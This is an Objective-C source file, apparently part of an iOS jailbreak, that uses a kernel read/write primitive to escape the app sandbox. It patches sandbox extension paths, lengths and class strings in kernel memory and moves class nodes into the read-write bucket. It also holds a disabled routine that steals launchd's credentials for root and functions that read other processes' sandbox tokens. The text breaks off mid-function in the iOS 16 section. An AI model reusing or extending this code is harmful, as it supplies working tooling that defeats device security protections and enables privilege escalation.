#include "../LaraKRW_prefix.h"
//
//  sbx.m
//  lara
//
//  Created by ruter on 05.04.26.
//

#import <Foundation/Foundation.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <dlfcn.h>
#include <string.h>
#include <stdarg.h>
#include <limits.h>
#include <stdlib.h>
#include <dirent.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <sys/xattr.h>
#include <mach/machine.h>

#include "lk_sbx.h"
#include "../lk_utils.h"
#include "../krw_bridge.h"
#include "../offsets_profile.h"
#include "../libkrw.h"

#define MAC_SYS_SANDBOX_EXTENSION_ISSUE 461

extern int64_t sandbox_extension_consume(const char *extension_token);

typedef void (*sbx_log_callback_t)(const char *message);
static sbx_log_callback_t g_sbx_log = NULL;

void sbx_setlogcallback(sbx_log_callback_t callback) {
    g_sbx_log = callback;
}

static void sbx_log(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void sbx_log(const char *fmt, ...) {
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (g_sbx_log) g_sbx_log(buf);
    printf("(sbx) %s\n", buf); fflush(stdout);
    NSLog(@"%s", buf);
}

#define KRW_LEN 0x20

#define OFF_PROC_PROC_RO       0x18
#define OFF_PROC_COMM          0x56c
#define OFF_PROC_RO_UCRED      0x30
#define OFF_UCRED_CR_LABEL     0x78
#define OFF_LABEL_SANDBOX      0x10
#define OFF_SANDBOX_EXT_SET    0x10
#define OFF_EXT_DATA           0x40
#define OFF_EXT_DATALEN        0x48

extern uint64_t VM_MIN_KERNEL_ADDRESS;
extern uint64_t t1sz_boot;
extern uint64_t pac_mask;

static bool ispac(void) {
    cpu_subtype_t cpusubtype = 0;
    size_t sz = sizeof(cpusubtype);
    if (sysctlbyname("hw.cpusubtype", &cpusubtype, &sz, NULL, 0) != 0) {
        return false;
    }
    return cpusubtype == CPU_SUBTYPE_ARM64E;
}

static inline uint64_t xpaci(uint64_t a) {
    if (!ispac()) return a;
    if (lara_profile_is_wide_va()) {
        return lara_profile_preserve_ptr(a);
    }
    if ((a & 0xFFFFFF0000000000ULL) == 0xFFFFFF0000000000ULL) return a;

    register uint64_t x0 asm("x0") = a;
    asm volatile(".long 0xDAC143E0" : "+r"(x0)); // XPACI X0
    return x0;
}

static inline uint64_t signptr(uint64_t v) {
    return lara_profile_preserve_ptr(v);
}

#define S(x) ({ uint64_t _v = xpaci(x); signptr(_v); })
static inline uint64_t sbx_pac39(uint64_t raw) {
    return lara_profile_preserve_ptr(raw);
}
#define K(x) (lara_profile_is_kptr((uint64_t)(x)) && lara_profile_normalize_ptr((uint64_t)(x)) > VM_MIN_KERNEL_ADDRESS)

static uint64_t smrdecode(uint64_t value, uint64_t base) {
    uint64_t bits = (base << (62 - (uint8_t)t1sz_boot));
    if ((value & bits) == 0) {
        return ((value & (0xFFFFFFFFFFFFC000ULL & ~bits)) | bits);
    }
    return (value & 0xFFFFFFFFFFFFFFE0ULL);
}

static uint64_t kreadsmrguess(uint64_t raw) {
    uint64_t pac = S(raw);
    if (K(pac)) return pac;

    uint64_t d2 = smrdecode(pac, 2);
    if (K(d2)) return d2;

    uint64_t d3 = smrdecode(pac, 3);
    if (K(d3)) return d3;

    return pac;
}

static void patchext(uint64_t ext) {
    uint64_t da = ds_kread64(ext + OFF_EXT_DATA);
    uint64_t dl = ds_kread64(ext + OFF_EXT_DATALEN);
    if (K(da) && dl > 0) {
        uint8_t buf[KRW_LEN];
        ds_kread(da, buf, KRW_LEN);
        buf[0] = '/'; buf[1] = 0;
        ds_kwrite(da, buf, KRW_LEN);
    }
    uint8_t chunk[KRW_LEN];
    ds_kread(ext + OFF_EXT_DATA, chunk, KRW_LEN);
    *(uint64_t*)(chunk + 0x08) = 1;
    *(uint64_t*)(chunk + 0x10) = 0xFFFFFFFFFFFFFFFFULL;
    ds_kwrite(ext + OFF_EXT_DATA, chunk, KRW_LEN);
}

static int patchchain(uint64_t hdr) {
    int n = 0;
    for (int i = 0; i < 64 && K(hdr); i++) {
        uint64_t ext = S(ds_kread64(hdr + 0x8));
        if (K(ext)) { patchext(ext); n++; }
        uint64_t next = ds_kread64(hdr);
        if (!next || !K(next)) break;
        hdr = S(next);
    }
    return n;
}

static void setrwclass(uint64_t hdr) {
    uint64_t ext = S(ds_kread64(hdr + 0x8));
    if (!K(ext)) return;
    uint64_t da = ds_kread64(ext + OFF_EXT_DATA);
    if (!K(da)) return;

    const char *rw = "com.apple.app-sandbox.read-write";
    uint8_t b1[KRW_LEN], b2[KRW_LEN];
    memset(b1, 0, KRW_LEN); memset(b2, 0, KRW_LEN);
    memcpy(b1, rw, KRW_LEN);
    ds_kwrite(da + 32, b1, KRW_LEN);
    ds_kwrite(da + 64, b2, KRW_LEN);

    uint8_t hb[KRW_LEN];
    ds_kread(hdr, hb, KRW_LEN);
    *(uint64_t*)(hb + 0x10) = da + 32;
    ds_kwrite(hdr, hb, KRW_LEN);
}

uint64_t sbx_ucredbyproc(uint64_t proc) {
    if (!proc) {
        sbx_log("ourproc is NULL");
        return 0;
    }

    uint64_t proc_ro_raw = ds_kread64(proc + OFF_PROC_PROC_RO);
    uint64_t proc_ro = S(proc_ro_raw);
    sbx_log("proc=0x%llx proc_ro_raw=0x%llx proc_ro=0x%llx", proc, proc_ro_raw, proc_ro);

    if (!K(proc_ro)) {
        sbx_log("proc_ro invalid");
        return 0;
    }

    sbx_log("scanning proc_ro for ucred...");
    uint64_t ucred = 0;
    for (uint32_t off = 0x10; off <= 0x40; off += 0x8) {
        uint64_t raw = ds_kread64(proc_ro + off);
        uint64_t smr = kreadsmrguess(raw);
        uint64_t pac = S(raw);
        sbx_log("  proc_ro+0x%x: raw=0x%llx smr=0x%llx pac=0x%llx", off, raw, smr, pac);

        if (K(smr)) {
            uint64_t maybe_label = S(ds_kread64(smr + OFF_UCRED_CR_LABEL));
            if (K(maybe_label)) {
                uint64_t maybe_sandbox = S(ds_kread64(maybe_label + OFF_LABEL_SANDBOX));
                if (K(maybe_sandbox)) {
                    sbx_log("found ucred at proc_ro+0x%x (SMR) = 0x%llx", off, smr);
                    ucred = smr;
                    break;
                }
            }
        }
        if (!ucred && K(pac)) {
            uint64_t maybe_label = S(ds_kread64(pac + OFF_UCRED_CR_LABEL));
            if (K(maybe_label)) {
                uint64_t maybe_sandbox = S(ds_kread64(maybe_label + OFF_LABEL_SANDBOX));
                if (K(maybe_sandbox)) {
                    sbx_log("found ucred at proc_ro+0x%x (PAC) = 0x%llx", off, pac);
                    ucred = pac;
                    break;
                }
            }
        }
    }
    
    if (!K(ucred)) {
        sbx_log("ucred not found in proc_ro");
        return 0;
    }

    return ucred;
}

static bool ios16_system(void);
static int ios16_sbx_escape(uint64_t self_proc);

static uint32_t sbx_class_bucket(const char *s) {
    uint32_t h = 5381;
    while (*s) { h = h * 33u + (uint32_t)(int8_t)*s++; }
    return h % 9u;
}

static int g_sbx_escaped = 0;

static int sbx_escape_once(uint64_t self_proc) {
    if (ios16_system()) {
        return ios16_sbx_escape(self_proc);
    }
    if (!self_proc) self_proc = ourproc();
    if (!self_proc) { sbx_log("ourproc failed"); return -1; }
    uint64_t proc_ro = sbx_pac39(ds_kread64(self_proc + OFF_PROC_PROC_RO));
    if (!K(proc_ro)) { sbx_log("proc_ro invalid"); return -1; }
    uint64_t ucred = sbx_pac39(ds_kread64(proc_ro + OFF_PROC_RO_UCRED));
    if (!K(ucred)) { sbx_log("ucred invalid"); return -1; }
    uint64_t label = sbx_pac39(ds_kread64(ucred + OFF_UCRED_CR_LABEL));
    uint64_t sandbox = K(label) ? sbx_pac39(ds_kread64(label + OFF_LABEL_SANDBOX)) : 0;
    uint64_t ext_set = K(sandbox) ? sbx_pac39(ds_kread64(sandbox + OFF_SANDBOX_EXT_SET)) : 0;
    sbx_log("proc_ro=0x%llx ucred=0x%llx label=0x%llx sandbox=0x%llx ext_set=0x%llx",
            proc_ro, ucred, label, sandbox, ext_set);
    if (!K(ext_set)) { sbx_log("ext_set invalid"); return -1; }

    // Preferred path when the process already owns a read-write extension
    // (bucket 0, e.g. its app-container extension): patch only that existing
    // extension's path/length in place. No list pointers or class-string
    // pointers are written, so hardware MTE tag stores stay consistent (#101).
    uint64_t hdr0 = sbx_pac39(ds_kread64(ext_set + 0*8));
    if (K(hdr0)) {
        uint64_t ext0 = sbx_pac39(ds_kread64(hdr0 + 0x08));
        for (int gi = 0; gi < 64 && K(ext0); gi++) {
            uint64_t d0 = 0, l0 = 0;
            if (ds_kread64_checked(ext0 + OFF_EXT_DATA, &d0) && K(d0) &&
                ds_kread64_checked(ext0 + OFF_EXT_DATALEN, &l0) && l0 >= 1) {
                uint64_t orig0 = 0;
                (void)ds_kread64_checked(d0, &orig0);
                sbx_log("bucket0 existing hdr=0x%llx ext=0x%llx data=0x%llx len=0x%llx",
                        hdr0, ext0, d0, l0);
                uint8_t pbuf[8] = { '/', 0, 0, 0, 0, 0, 0, 0 };
                ds_kwrite(d0, pbuf, 8);
                ds_kwrite64(ext0 + OFF_EXT_DATALEN, 1);
                int fd0 = open("/var/mobile/.rooootwashere", O_WRONLY | O_CREAT | O_TRUNC, 0644);
                sbx_log("test open /var/mobile/.rooootwashere fd=%d errno=%d (bucket0 existing)", fd0, errno);
                if (fd0 >= 0) {
                    // Verify xattr access too — container-class extensions
                    // grant file I/O but not xattr ops (#148).
                    errno = 0;
                    int xr = setxattr("/var/mobile/.rooootwashere",
                                      "com.apple.lara.sbxtest", "1", 1, 0, 0);
                    int xe = errno;
                    if (xr == 0) {
                        removexattr("/var/mobile/.rooootwashere",
                                    "com.apple.lara.sbxtest", 0);
                    }
                    close(fd0);
                    unlink("/var/mobile/.rooootwashere");
                    if (xr == 0) {
                        sbx_log("escaped! (file+xattr verified)");
                        return 0;
                    }
                    sbx_log("bucket0 file ok but xattr failed errno=%d; trying next method", xe);
                }
                ds_kwrite64(d0, orig0);
                ds_kwrite64(ext0 + OFF_EXT_DATALEN, l0);
            }
            uint64_t nextExtRaw = 0;
            if (!ds_kread64_checked(ext0 + 0x00, &nextExtRaw)) break;
            uint64_t nextExt = sbx_pac39(nextExtRaw);
            if (!K(nextExt) || nextExt == ext0) break;
            ext0 = nextExt;
        }
    } else {
        sbx_log("no bucket0 class node");
    }

    // Option A seed: ask libsandbox to issue + consume a real read-write
    // extension for a probe directory in our container. The kernel then
    // creates the bucket-0 class node and class string pointer with correct
    // tags; we only patch that extension's path/length in place (no pointer
    // synthesis, so hardware MTE stays consistent, #101).
    {
        typedef char *(*sbx_issue_fn)(const char *, const char *, uint32_t);
        sbx_issue_fn issue = (sbx_issue_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_issue_file_to_self");
        if (!issue) issue = (sbx_issue_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_issue_file");
        if (!issue) {
            sbx_log("seed: sandbox_extension_issue_file_to_self unavailable");
        } else {
            NSArray<NSString *> *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
            NSString *probeDir = docs.count ? [docs.firstObject stringByAppendingPathComponent:@"sbx_probe"] : nil;
            if (probeDir.length) {
                [[NSFileManager defaultManager] createDirectoryAtPath:probeDir withIntermediateDirectories:YES attributes:nil error:nil];
                const char *probePath = probeDir.fileSystemRepresentation;
                errno = 0;
                char *tok = issue("com.apple.app-sandbox.read-write", probePath, 0);
                if (!tok) {
                    sbx_log("seed: issue failed errno=%d (%s)", errno, strerror(errno));
                } else {
                    int64_t handle = sandbox_extension_consume(tok);
                    free(tok);
                    if (handle < 0) {
                        sbx_log("seed: consume failed handle=%lld errno=%d", (long long)handle, errno);
                    } else {
                        uint64_t newSet = sbx_pac39(ds_kread64(sandbox + OFF_SANDBOX_EXT_SET));
                        uint64_t h0 = K(newSet) ? sbx_pac39(ds_kread64(newSet + 0*8)) : 0;
                        uint64_t e0 = K(h0) ? sbx_pac39(ds_kread64(h0 + 0x08)) : 0;
                        sbx_log("seed: issued handle=%lld newSet=0x%llx hdr0=0x%llx ext0=0x%llx",
                                (long long)handle, newSet, h0, e0);
                        for (int gi = 0; gi < 64 && K(e0); gi++) {
                            uint64_t eh = 0, d0 = 0, l0 = 0;
                            if (ds_kread64_checked(e0 + 0x08, &eh) && eh == (uint64_t)handle &&
                                ds_kread64_checked(e0 + OFF_EXT_DATA, &d0) && K(d0) &&
                                ds_kread64_checked(e0 + OFF_EXT_DATALEN, &l0) && l0 >= 1) {
                                uint64_t orig0 = 0;
                                (void)ds_kread64_checked(d0, &orig0);
                                uint8_t pbuf[8] = { '/', 0, 0, 0, 0, 0, 0, 0 };
                                ds_kwrite(d0, pbuf, 8);
                                ds_kwrite64(e0 + OFF_EXT_DATALEN, 1);
                                int fd0 = open("/var/mobile/.rooootwashere", O_WRONLY | O_CREAT | O_TRUNC, 0644);
                                sbx_log("test open /var/mobile/.rooootwashere fd=%d errno=%d (seed extension)", fd0, errno);
                                if (fd0 >= 0) {
                                    errno = 0;
                                    int xr = setxattr("/var/mobile/.rooootwashere",
                                                      "com.apple.lara.sbxtest", "1", 1, 0, 0);
                                    if (xr == 0) removexattr("/var/mobile/.rooootwashere",
                                                              "com.apple.lara.sbxtest", 0);
                                    close(fd0);
                                    unlink("/var/mobile/.rooootwashere");
                                    if (xr == 0) {
                                        sbx_log("escaped! (seed, file+xattr verified)");
                                        return 0;
                                    }
                                    sbx_log("seed file ok but xattr failed errno=%d", errno);
                                }
                                ds_kwrite64(d0, orig0);
                                ds_kwrite64(e0 + OFF_EXT_DATALEN, l0);
                                break;
                            }
                            uint64_t nextRaw = 0;
                            if (!ds_kread64_checked(e0 + 0x00, &nextRaw)) break;
                            uint64_t next = sbx_pac39(nextRaw);
                            if (!K(next) || next == e0) break;
                            e0 = next;
                        }
                    }
                }
            }
        }
    }

    // Option B: pick one existing class node in bucket 4 (read class), move only that node to bucket 0.
    uint64_t prev = 0, hdr = sbx_pac39(ds_kread64(ext_set + 4*8));
    int guard = 0;
    while (K(hdr) && guard++ < 64) {
        uint64_t ext = sbx_pac39(ds_kread64(hdr + 0x08));
        if (K(ext)) {
            uint64_t data = ds_kread64(ext + OFF_EXT_DATA);
            uint64_t dl = ds_kread64(ext + OFF_EXT_DATALEN);
            if (K(data) && dl >= 0x41) break;
        }
        prev = hdr;
        hdr = sbx_pac39(ds_kread64(hdr + 0x00));
    }
    if (!K(hdr)) { sbx_log("no suitable class node in bucket 4"); return -1; }
    uint64_t ext_raw = 0, data = 0, dl = 0;
    if (!ds_kread64_checked(hdr + 0x08, &ext_raw)) { sbx_log("ext read failed"); return -1; }
    uint64_t ext = sbx_pac39(ext_raw);
    if (!K(ext)) { sbx_log("ext invalid 0x%llx", ext); return -1; }
    if (!ds_kread64_checked(ext + OFF_EXT_DATA, &data) || !K(data)) {
        sbx_log("chosen ext data invalid 0x%llx; aborting before hdr write", data);
        return -1;
    }
    if (!ds_kread64_checked(ext + OFF_EXT_DATALEN, &dl) || dl < 0x41) {
        sbx_log("chosen ext len invalid 0x%llx (need >=0x41); aborting", dl);
        return -1;
    }
    uint64_t classPtr = data + 0x20;
    if (!K(classPtr)) { sbx_log("class ptr invalid 0x%llx", classPtr); return -1; }
    sbx_log("chosen hdr=0x%llx ext=0x%llx data=0x%llx len=0x%llx classPtr=0x%llx",
            hdr, ext, data, dl, classPtr);

    // Pre-write validation of oldClassPtr before touching classPtr data.
    uint64_t preOldClass = 0;
    if (!ds_kread64_checked(hdr + 0x10, &preOldClass) || !K(preOldClass)) {
        sbx_log("pre-write oldClassPtr invalid (0x%llx); aborting before any write", preOldClass);
        return -1;
    }
    uint64_t classWord0 = 0;
    uint64_t cptr_aligned = sbx_pac39(preOldClass) & ~0xfULL;
    if (kread64(cptr_aligned, &classWord0) == 0) {
        char preview[9];
        memcpy(preview, &classWord0, 8);
        for (int i = 0; i < 8; i++) if (preview[i] < 0x20 || preview[i] > 0x7e) preview[i] = '.';
        preview[8] = 0;
        sbx_log("pre-write oldClassPtr=0x%llx first_qword=0x%llx ascii='%s'",
                preOldClass, classWord0, preview);
    }

    const char *rw = "com.apple.app-sandbox.read-write";
    uint8_t cls[33]; memset(cls, 0, sizeof(cls)); memcpy(cls, rw, strlen(rw));
    uint64_t oldClassPtr = 0;
    if (!ds_kread64_checked(hdr + 0x10, &oldClassPtr) || !K(oldClassPtr)) {
        sbx_log("old hdr class ptr invalid 0x%llx; aborting before hdr write", oldClassPtr);
        return -1;
    }

    // Preferred path: overwrite the existing class-string allocation in place.
    // hdr+0x10 keeps its kernel-created pointer and MTE tag (no synthesized
    // tagged pointer that can mismatch hardware MTE tags on A19 Pro, #101).
    // The old string is 26 chars + NUL; the new string is 32 chars + NUL. If
    // the byte at +32 is already NUL (32-byte kalloc slot padding/next zero),
    // write exactly the 32 chars and rely on that existing terminator.
    uint64_t oldStr[4] = {0, 0, 0, 0};
    int oldStrOk = 1;
    for (int q = 0; q < 4; q++) {
        if (!ds_kread64_checked(oldClassPtr + (uint64_t)q * 8, &oldStr[q])) { oldStrOk = 0; break; }
    }
    uint64_t oldTail32 = 0;
    if (!ds_kread64_checked(oldClassPtr + 32, &oldTail32)) oldTail32 = 0xffffffffffffffffULL;
    bool moved = false;
    bool inPlaceTried = false;
    if (oldStrOk && (oldTail32 & 0xffULL) == 0) {
        inPlaceTried = true;
        int wrote = 1;
        for (int q = 0; q < 4; q++) {
            uint64_t v = 0; memcpy(&v, cls + q * 8, 8);
            if (!ds_kwrite64_checked(oldClassPtr + (uint64_t)q * 8, v)) { wrote = 0; break; }
        }
        for (int q = 0; q < 4 && wrote; q++) {
            uint64_t got = 0, want = 0;
            memcpy(&want, cls + q * 8, 8);
            if (!ds_kread64_checked(oldClassPtr + (uint64_t)q * 8, &got) || got != want) wrote = 0;
        }
        if (wrote) {
            sbx_log("class string written in-place at 0x%llx (existing NUL at +32)", oldClassPtr);
            // Move the class node from bucket 4 (read) to bucket 0 (read-write).
            uint64_t next = sbx_pac39(ds_kread64(hdr + 0x00));
            if (prev) ds_kwrite64(prev + 0x00, next);
            else ds_kwrite64(ext_set + 4*8, next);
            uint64_t newhead = sbx_pac39(ds_kread64(ext_set + 0*8));
            ds_kwrite64(hdr + 0x00, newhead);
            ds_kwrite64(ext_set + 0*8, hdr);
            moved = true;
            uint8_t pbuf[8] = { '/', 0, 0, 0, 0, 0, 0, 0 };
            ds_kwrite(data, pbuf, 8);
            ds_kwrite64(ext + OFF_EXT_DATALEN, 1);
            int fd_w = open("/var/mobile/.rooootwashere", O_WRONLY | O_CREAT | O_TRUNC, 0644);
            sbx_log("test open /var/mobile/.rooootwashere fd=%d errno=%d (in-place class string)", fd_w, errno);
            if (fd_w >= 0) {
                close(fd_w);
                unlink("/var/mobile/.rooootwashere");
                sbx_log("escaped!");
                return 0;
            }
            // Restore the original class string before trying the fallback.
            for (int q = 0; q < 4; q++) ds_kwrite64_checked(oldClassPtr + (uint64_t)q * 8, oldStr[q]);
        } else {
            for (int q = 0; q < 4; q++) ds_kwrite64_checked(oldClassPtr + (uint64_t)q * 8, oldStr[q]);
        }
    }
    if (!inPlaceTried) {
        sbx_log("in-place class string unavailable (oldTail32=0x%llx); using class buffer", oldTail32);
    }

    // Fallback: write the new class string into the existing extension data
    // allocation and repoint hdr+0x10. Needed when the old string's +32 byte
    // is not NUL (no room for the longer class name without a pointer swap).
    for (int q = 0; q < 4; q++) {
        uint64_t v = 0; memcpy(&v, cls + q * 8, 8);
        if (!ds_kwrite64_checked(classPtr + (uint64_t)q * 8, v)) {
            sbx_log("class string write failed q=%d", q);
            return -1;
        }
    }
    uint64_t tail = 0;
    if (!ds_kread64_checked(classPtr + 32, &tail)) { sbx_log("class tail read failed"); return -1; }
    tail = (tail & ~0xffULL) | 0ULL;
    if (!ds_kwrite64_checked(classPtr + 32, tail)) { sbx_log("class tail write failed"); return -1; }
    for (int q = 0; q < 4; q++) {
        uint64_t got = 0, want = 0; memcpy(&want, cls + q * 8, 8);
        if (!ds_kread64_checked(classPtr + (uint64_t)q * 8, &got) || got != want) {
            sbx_log("class string verify failed q=%d", q);
            return -1;
        }
    }
    if (!moved) {
        uint64_t next = sbx_pac39(ds_kread64(hdr + 0x00));
        if (prev) ds_kwrite64(prev + 0x00, next);
        else ds_kwrite64(ext_set + 4*8, next);
        uint64_t newhead = sbx_pac39(ds_kread64(ext_set + 0*8));
        ds_kwrite64(hdr + 0x00, newhead);
        ds_kwrite64(ext_set + 0*8, hdr);
    }
    uint8_t pbuf[8] = { '/', 0, 0, 0, 0, 0, 0, 0 };
    ds_kwrite(data, pbuf, 8);
    ds_kwrite64(ext + OFF_EXT_DATALEN, 1);
    if (!ds_kwrite64_checked(hdr + 0x10, classPtr)) {
        sbx_log("hdr class ptr write failed; restoring 0x%llx", oldClassPtr);
        ds_kwrite64_checked(hdr + 0x10, oldClassPtr);
        return -1;
    }
    uint64_t verifyClassPtr = 0;
    if (!ds_kread64_checked(hdr + 0x10, &verifyClassPtr) || verifyClassPtr != classPtr) {
        sbx_log("hdr class ptr verify failed got=0x%llx want=0x%llx; restoring",
                verifyClassPtr, classPtr);
        ds_kwrite64_checked(hdr + 0x10, oldClassPtr);
        return -1;
    }
    int fd_w = open("/var/mobile/.rooootwashere", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    sbx_log("test open /var/mobile/.rooootwashere fd=%d errno=%d (class-ptr fallback)", fd_w, errno);
    if (fd_w >= 0) {
        close(fd_w);
        unlink("/var/mobile/.rooootwashere");
        sbx_log("escaped!");
        return 0;
    }
    sbx_log("sandbox escape verification failed (errno=%d: %s)", errno, strerror(errno));
    return -1;
}

int sbx_escape(uint64_t self_proc) {
    if (g_sbx_escaped) {
        sbx_log("sandbox already escaped in this process; skipping re-escape");
        return 0;
    }
    int rc = sbx_escape_once(self_proc);
    if (rc == 0) g_sbx_escaped = 1;
    return rc;
}

// broken
int sbx_elevate(void) {
    sbx_log("sbx_elevate disabled on 27.0 (proc+0x10 is parent, not ucred)");
    return -1;
    uint64_t launchd = procbyname("launchd");
    if (!launchd && islcruntime()) {
        launchd = procbypid(1);
        if (launchd) {
            sbx_log("resolved launchd via pid 1 fallback: 0x%llx", launchd);
        }
    }
    if (!launchd) {
        sbx_log("could not find launchd");
        return -1;
    }
    
    uint64_t launchducred = sbx_ucredbyproc(launchd);
    if (!launchducred) {
        sbx_log("failed to get valid ucred from launchd");
        return -1;
    }
    sbx_log("launchd ucred: 0x%llx", launchducred);
    
    uint64_t self_proc = ds_get_our_proc();
    if (!self_proc && islcruntime()) {
        sbx_log("ds_get_our_proc() returned 0x0 during elevate; trying ourproc() fallback...");
        self_proc = ourproc();
    }
    if (!self_proc) {
        sbx_log("failed to get our proc");
        return -1;
    }
    sbx_log("ourproc: 0x%llx", self_proc);
    
    uint64_t ourucredraw = ds_kread64(self_proc + 0x10);
    uint64_t ourucred = S(ourucredraw);
    sbx_log("ourucred: 0x%llx", ourucred);
    
    ds_kwrite64(self_proc + 0x10, launchducred);
    
    if (getuid() == 0) {
        sbx_log("elevate success!");
        return 0;
    }
    
    sbx_log("elevate failed, uid: %d", getuid());
    return -1;
}

uint64_t sbx_gettoken(pid_t pid) {
    sbx_log("attempting proc lookup...");
    sleep(2);

    uint64_t proc = procbypid(pid);
    sbx_log("proc result = 0x%llx", proc);

    if (!proc) {
        sbx_log("(%d) failed to find process", pid);
        return 0;
    }

    sbx_log("attempting ucred lookup...");
    sleep(2);

    uint64_t ucred = sbx_ucredbyproc(proc);
    sbx_log("ucred = 0x%llx", ucred);

    if (!ucred) {
        sbx_log("(%d) failed to get ucred", pid);
        return 0;
    }

    sbx_log("reading cr_label...");
    sleep(2);

    uint64_t label_addr = ucred + OFF_UCRED_CR_LABEL;
    sbx_log("label addr = 0x%llx", label_addr);

    uint64_t label = S(ds_kread64(label_addr));
    sbx_log("label = 0x%llx", label);

    if (!K(label)) {
        sbx_log("(%d) invalid cr_label", pid);
        return 0;
    }

    sbx_log("reading sandbox pointer...");
    sleep(2);

    uint64_t sandbox_addr = label + OFF_LABEL_SANDBOX;
    sbx_log("sandbox addr = 0x%llx", sandbox_addr);

    uint64_t sandbox = S(ds_kread64(sandbox_addr));
    sbx_log("sandbox = 0x%llx", sandbox);

    if (!K(sandbox)) {
        sbx_log("(%d) no sandbox", pid);
        return 0;
    }

    sbx_log("reading ext_set...");
    sleep(2);

    uint64_t extset_addr = sandbox + OFF_SANDBOX_EXT_SET;
    sbx_log("ext_set addr = 0x%llx", extset_addr);

    uint64_t ext_set = S(ds_kread64(extset_addr));
    sbx_log("ext_set = 0x%llx", ext_set);

    if (!K(ext_set)) {
        sbx_log("(%d) invalid ext_set", pid);
        return 0;
    }

    sbx_log("scanning ext_set slots...");
    sleep(2);

    for (int i = 0; i < 16; i++) {

        uint64_t slot_addr = ext_set + (i * 8);
        sbx_log("  [slot %d] hdr addr = 0x%llx", i, slot_addr);
        sleep(1);

        uint64_t hdr = S(ds_kread64(slot_addr));
        sbx_log("  [slot %d] hdr = 0x%llx", i, hdr);

        if (!K(hdr)) {
            sbx_log("  [slot %d] invalid hdr", i);
            continue;
        }

        uint64_t ext_ptr_addr = hdr + 0x8;
        sbx_log("  [slot %d] ext ptr addr = 0x%llx", i, ext_ptr_addr);
        sleep(1);

        uint64_t ext = S(ds_kread64(ext_ptr_addr));
        sbx_log("  [slot %d] ext = 0x%llx", i, ext);

        if (!K(ext)) continue;

        uint64_t data_ptr = S(ds_kread64(ext + OFF_EXT_DATA));
        sbx_log("  [slot %d] token buffer ptr = 0x%llx", i, data_ptr);
        sleep(1);

        char token[0x400];
        memset(token, 0, sizeof(token));

        if (K(data_ptr)) {
            ds_kread(data_ptr, token, sizeof(token) - 1);
        }

        sbx_log("  [slot %d] token = %s", i, token);

        return data_ptr;
    }

    sbx_log("no valid token found");
    return 0;
}

char *sbx_copytoken(pid_t pid) {
    uint64_t proc = procbypid(pid);
    if (!proc) return NULL;

    uint64_t ucred = sbx_ucredbyproc(proc);
    if (!ucred) return NULL;

    uint64_t label = S(ds_kread64(ucred + OFF_UCRED_CR_LABEL));
    if (!K(label)) return NULL;

    uint64_t sandbox = S(ds_kread64(label + OFF_LABEL_SANDBOX));
    if (!K(sandbox)) return NULL;

    uint64_t ext_set = S(ds_kread64(sandbox + OFF_SANDBOX_EXT_SET));
    if (!K(ext_set)) return NULL;

    for (int i = 0; i < 16; i++) {
        uint64_t hdr = S(ds_kread64(ext_set + (i * 8)));
        if (!K(hdr)) continue;

        uint64_t ext = S(ds_kread64(hdr + 0x8));
        if (!K(ext)) continue;

        uint64_t data_ptr = S(ds_kread64(ext + OFF_EXT_DATA));
        uint64_t data_len = ds_kread64(ext + OFF_EXT_DATALEN);
        if (!K(data_ptr) || data_len == 0) continue;

        size_t max_len = 0x2000;
        size_t read_len = (size_t)data_len;
        if (read_len > max_len) read_len = max_len;

        char *out = calloc(1, read_len + 1);
        if (!out) return NULL;

        ds_kread(data_ptr, out, read_len);
        out[read_len] = 0;
        return out;
    }

    return NULL;
}

void sbx_freestr(char *s) {
    free(s);
}

typedef char *(*sandbox_extension_issue_file_t)(const char *extension_class, const char *path, int flags);
typedef void (*sandbox_extension_free_t)(char *token);

char *sbx_issue_token(const char *extension_class, const char *path) {
    if (!extension_class || !path) return NULL;

    void *h = dlopen("libsandbox.dylib", RTLD_NOW);
    if (!h) h = dlopen("/usr/lib/libsandbox.dylib", RTLD_NOW);
    if (!h) return NULL;

    sandbox_extension_issue_file_t issue =
        (sandbox_extension_issue_file_t)dlsym(h, "sandbox_extension_issue_file");
    if (!issue) return NULL;

    char *token = issue(extension_class, path, 0);
    if (!token) return NULL;

    char *copy = strdup(token);

    sandbox_extension_free_t sfree = (sandbox_extension_free_t)dlsym(h, "sandbox_extension_free");
    if (sfree) {
        sfree(token);
    } else {
        free(token);
    }

    return copy;
}

#pragma mark - iOS 16

#define IOS16_OFF_SANDBOX_EXT_TABLE 0x08
#define IOS16_OFF_EXT_META          0x50
#define IOS16_BUCKET_COUNT          18
#define IOS16_TARGET_PATH           "/"
#define K_ios16(x) ds_isvalid((uint64_t)(x))

static bool ios16_system(void) {
    NSOperatingSystemVersion version = [[NSProcessInfo processInfo] operatingSystemVersion];
    return version.majorVersion == 16;
}

static bool ios16_write64_in_block(uint64_t addr, uint64_t value) {
    uint64_t base = addr & ~(uint64_t)(KRW_LEN - 1);
    uint64_t off = addr - base;
    if (off + sizeof(uint64_t) > KRW_LEN) {
        return false;
    }

    uint8_t buf[KRW_LEN];
    ds_kread(base, buf, KRW_LEN);
    *(uint64_t *)(buf + off) = value;
    ds_kwritezoneelement(base, buf, KRW_LEN);
    return true;
}

static bool ios16_class_name_is(uint64_t class_ptr, const char *expected) {
    if (!K_ios16(class_ptr) || !expected) return false;

    size_t len = strlen(expected);
    if (len > 32) len = 32;

    char got[33] = {0};
    for (size_t off = 0; off < len; off += 8) {
        uint64_t q = ds_kread64(class_ptr + off);
        size_t n = len - off;
        if (n > 8) n = 8;
        memcpy(got + off, &q, n);
    }
    return memcmp(got, expected, len) == 0;
}

static bool ios16_class_name_known(uint64_t class_ptr) {
    return ios16_class_name_is(class_ptr, "com.apple.sandbox.container") ||
           ios16_class_name_is(class_ptr, "com.apple.sandbox.executable") ||
           ios16_class_name_is(class_ptr, "com.apple.app-sandbox.read") ||
           ios16_class_name_is(class_ptr, "com.apple.app-sandbox.read-write") ||
           ios16_class_name_is(class_ptr, "com.apple.app-sandbox.write");
}

static bool ios16_ext_table_looks_valid(uint64_t table) {
    if (!K_ios16(table)) return false;

    for (int bucket = 0; bucket < IOS16_BUCKET_COUNT; bucket++) {
